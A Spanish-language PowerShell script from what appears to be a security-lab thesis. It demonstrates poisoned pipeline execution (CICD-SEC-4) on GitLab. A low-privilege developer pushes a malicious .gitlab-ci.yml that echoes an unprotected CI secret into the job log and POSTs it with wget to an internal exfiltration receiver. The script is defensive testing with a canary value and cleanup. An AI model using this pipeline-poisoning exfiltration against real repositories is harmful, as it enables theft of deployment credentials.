<#
.SYNOPSIS
  CP-01 (CICD-SEC-4): ejecucion envenenada del pipeline. Demuestra que el perfil
  P1 (Developer en app-objetivo), que no puede leer la variable protegida desde
  la interfaz, recupera su valor controlando la definicion del pipeline.
.DESCRIPTION
  Se autentica como P1 con su contrasena (docker/.env), sube en una rama nueva un
  .gitlab-ci.yml que lee la variable sin proteger y la envia al receptor interno,
  espera al pipeline y comprueba que el testigo aparece en el registro del trabajo.
  Escribe el informe en cp-01/resultados/. Re-ejecutable: contra el estado
  mitigado (variable protegida) el testigo no aparecera y el criterio fallara.
  No usa root. Para limpiar la huella: Revertir-Ataque.ps1.
#>
. (Join-Path $PSScriptRoot '../../Ataques-Comun.ps1')

$proyecto = 'tfm/equipo-a/app-objetivo'
$rama = 'ataque-cp01'
$testigo = 'TESTIGO-CP01-7f3a9c2e'
$yaml = @'
# PIPELINE ENVENENADO (CP-01). Lo sube P1 en una rama propia. Lee la variable
# CI/CD sin proteger y la saca por el registro y hacia el receptor interno.
exfil-cp01:
  stage: build
  image: alpine:3.21
  variables:
    GIT_STRATEGY: none
  script:
    - echo "CP01-INICIO"
    - echo "CP01 secreto recuperado=$DEPLOY_TOKEN_CP01"
    - wget -qO- -T 10 --post-data="cp01 $DEPLOY_TOKEN_CP01" http://exfil-receiver:9000/cp01 || true
    - echo "CP01-FIN"
'@

$valores = Leer-Env
Push-Location $DirDocker
try {
    Iniciar-Ataque $valores
    Write-Host '== CP-01: autenticando como P1' -ForegroundColor Cyan
    $tk = Token-Perfil 'p1-dev' 'LAB_P1_PASSWORD' $valores
    $id = (Api-Como $tk GET "/projects/$([Uri]::EscapeDataString($proyecto))").id

    Write-Host "== Subiendo pipeline envenenado en la rama '$rama'"
    # Si la rama quedo de un intento anterior, se elimina para partir limpio.
    try { Api-Como $tk DELETE "/projects/$id/repository/branches/$rama" | Out-Null } catch { }
    $commit = Api-Como $tk POST "/projects/$id/repository/commits" @{
        branch = $rama; start_branch = 'main'
        commit_message = 'CP-01: pipeline envenenado (prueba de penetracion)'
        actions = @(@{ action = 'update'; file_path = '.gitlab-ci.yml'; content = $yaml })
    }

    Write-Host '== Esperando al pipeline'
    $idPl = $null; $limite = (Get-Date).AddMinutes(2)
    do { Start-Sleep -Seconds 2; $pl = Api-Como-Lista $tk "/projects/$id/pipelines?ref=$rama"; if ($pl) { $idPl = ($pl | Sort-Object id -Descending)[0].id } } while (-not $idPl -and (Get-Date) -lt $limite)
    if (-not $idPl) { throw "No ha arrancado ningun pipeline en la rama $rama." }
    $estado = Esperar-Pipeline $tk $id $idPl

    $trabajo = Api-Como-Lista $tk "/projects/$id/pipelines/$idPl/jobs" | Where-Object { $_.name -eq 'exfil-cp01' } | Select-Object -First 1
    $log = if ($trabajo) { Log-Trabajo $tk $id $trabajo.id } else { '' }
    $exito = $log -match [regex]::Escape($testigo)
    # Solo se busca/limpia la linea si el secreto aparece; si no (p. ej. ya mitigado), no se
    # llama a ningun metodo sobre un valor nulo (evita que el ataque casque en vez de dar FALLO).
    $lineaSecreto = $null
    if ($exito) {
        $lineaSecreto = $log -split "`n" | Where-Object { $_ -match ([regex]::Escape($testigo)) -and $_ -notmatch 'echo ' } | Select-Object -First 1
        if ($lineaSecreto) {
            $lineaSecreto = (($lineaSecreto.Trim()) -replace "\x1b\[[0-9;]*m", "") -replace "\x1b\[0K", ""
            $i = $lineaSecreto.IndexOf('CP01 secreto'); if ($i -ge 0) { $lineaSecreto = $lineaSecreto.Substring($i) }
        }
    }


    $ev = @(
        "# Evidencia CP-01 (CICD-SEC-4): ejecucion envenenada del pipeline",
        "",
        "- Fecha: $((Get-Date).ToString('yyyy-MM-dd HH:mm:ss zzz'))",
        "- Actor: p1-dev (perfil P1, rol Developer; autenticado con su contrasena, sin root)",
        "- Proyecto: $proyecto",
        "- Rama: $rama   Commit: $($commit.id)",
        "- Pipeline: #$idPl ($estado)   Trabajo: exfil-cp01 (#$($trabajo.id)) en $($trabajo.runner.description)",
        "",
        "## Criterio de exito",
        "P1 recupera el valor del secreto testigo ($testigo), que no puede ver en la interfaz.",
        "",
        "## Resultado: $(if ($exito) { 'EXITO (secreto recuperado)' } else { 'FALLO (secreto no recuperado)' })",
        "",
        "Linea del registro del trabajo que lo demuestra:",
        '```',
        $(if ($lineaSecreto) { $lineaSecreto } else { '(no aparece el secreto en el registro)' }),
        '```',
        "",
        "El mismo trabajo envia el valor al receptor interno (http://exfil-receiver:9000/cp01); la red del laboratorio no tiene salida a Internet."
    )
    $ruta = Escribir-Evidencia 'cp-01' $ev
    Write-Host "== Evidencia: $ruta"
    if ($exito) { Write-Host "CP-01 EXITO: $lineaSecreto" -ForegroundColor Green; exit 0 }
    Write-Host "CP-01 FALLO: el secreto no aparece (pipeline $estado)." -ForegroundColor Yellow; exit 1
}
finally { if ($tk) { Revocar-Token $tk }; Pop-Location }
